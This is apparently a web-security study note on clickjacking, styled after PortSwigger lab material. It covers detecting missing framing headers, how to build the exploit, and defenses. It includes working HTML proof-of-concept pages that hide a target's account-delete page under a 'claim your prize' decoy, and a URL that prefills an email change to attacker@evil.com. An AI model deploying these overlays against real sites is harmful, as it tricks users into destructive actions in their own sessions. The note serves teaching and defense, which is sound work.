# 🖱️ Clickjacking
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** A sensitive page can be framed by another site, letting an attacker overlay it and trick the victim into clicking hidden buttons.
>
> **FLOW:** CHECK FRAMEABILITY → OVERLAY DECOY → ALIGN TARGET BUTTON → BAIT THE CLICK
>
> **PRIMARY CHECKS:** missing `X-Frame-Options` / `frame-ancestors` CSP
>
> **GOAL:** Trick the victim into performing an action (delete account, confirm, transfer) they didn't intend.

---

## 🎯 OBJECTIVE

Load the target page in a transparent iframe over a decoy ("Click to win!"), positioned so the victim's click lands on a real, sensitive button in *their* authenticated session. It works only when the target forgets to forbid framing — so the first and often only test is whether the page frames at all.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Try to frame the target. If it renders inside your iframe, it's clickjackable.
> - Missing `X-Frame-Options: DENY|SAMEORIGIN`
> - Missing `Content-Security-Policy: frame-ancestors 'self'`

```html
<iframe src="https://target/my-account" width="800" height="600"></iframe>
<!-- if it loads → vulnerable -->
```

---

# 💥 02 — EXPLOITATION

## Basic overlay
```html
<style>
  iframe { position:absolute; top:0; left:0; width:1000px; height:700px;
           opacity:0.0001; z-index:2; }
  #decoy { position:absolute; z-index:1; }
</style>
<div id="decoy">
  <h1>Click the button to claim your prize 🎁</h1>
  <button style="position:absolute; top:510px; left:60px;">CLAIM</button>
</div>
<iframe src="https://target/my-account/delete"></iframe>
```
Adjust `top`/`left` so the invisible real button sits exactly under the decoy button.

## With prefilled input (clickjacking + a little help)
> [!WHEN]
> The sensitive action needs a field filled — prefill it via URL params the target accepts, then clickjack the submit.
```html
<iframe src="https://target/email?email=attacker@evil.com"></iframe>
```

## Multi-step / drag (advanced)
```text
- Chain two framed clicks for confirm dialogs
- Combine with a DOM XSS that only triggers via a user gesture ("clickjacking to deliver XSS")
```

> [!WARNING]
> Frame-busting JS alone is weak — `sandbox` attributes on the iframe (`sandbox="allow-forms allow-scripts"` minus `allow-top-navigation`) can neutralize naive busters.

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> A single click on your decoy triggers the real action in the framed, authenticated target (account deleted / email changed). The iframe must load (no framing protection) for this to work.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| **`CSP: frame-ancestors 'self'`** | Modern, flexible anti-framing (preferred) |
| `X-Frame-Options: DENY`/`SAMEORIGIN` | Legacy but widely honoured |
| `SameSite` cookies | Reduce authenticated actions in a cross-site frame |
| Re-auth for sensitive actions | A stray click can't confirm a password prompt |

---

# ⚡ 05 — QUICK REFERENCE

| Step | Action |
|---|---|
| Test | frame the page; does it load? |
| Headers | check `X-Frame-Options` / `frame-ancestors` |
| Overlay | transparent iframe + decoy, align buttons |
| Prefill | pass sensitive value via URL param |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **If the page won't frame, there's no clickjacking — so test framing first.** The whole attack is an invisible iframe over a decoy with the real button positioned under the fake one. The fix is server-sent framing policy (`frame-ancestors`/`X-Frame-Options`); client-side frame-busting is bypassable. Impact scales with what one click can do in the victim's session.

---

# 🧰 OPERATOR ARSENAL

### Full PoC (align the invisible button)
```html
<style>
 iframe{position:absolute;top:0;left:0;width:1000px;height:700px;opacity:0.0001;z-index:2;}
 #bait{position:absolute;top:495px;left:60px;z-index:1;}
</style>
<div id="bait"><button>Claim your free prize 🎁</button></div>
<iframe src="https://target/my-account/delete"></iframe>
```
### Tune alignment
```text
Set opacity:0.5 while positioning → line the real button under #bait → then 0.0001.
Prefill sensitive fields via URL: <iframe src=".../email?email=attacker@evil.com">
```
### Header check
```bash
curl -sI https://target/my-account | grep -iE 'x-frame-options|content-security-policy'
# empty / no frame-ancestors = framable = vulnerable
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Confirmed the page actually frames (no XFO / frame-ancestors)
> - [ ] Overlaid decoy; aligned real button under the bait
> - [ ] Prefilled any required field via URL param
> - [ ] Verified one click triggers the real action in the framed session

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
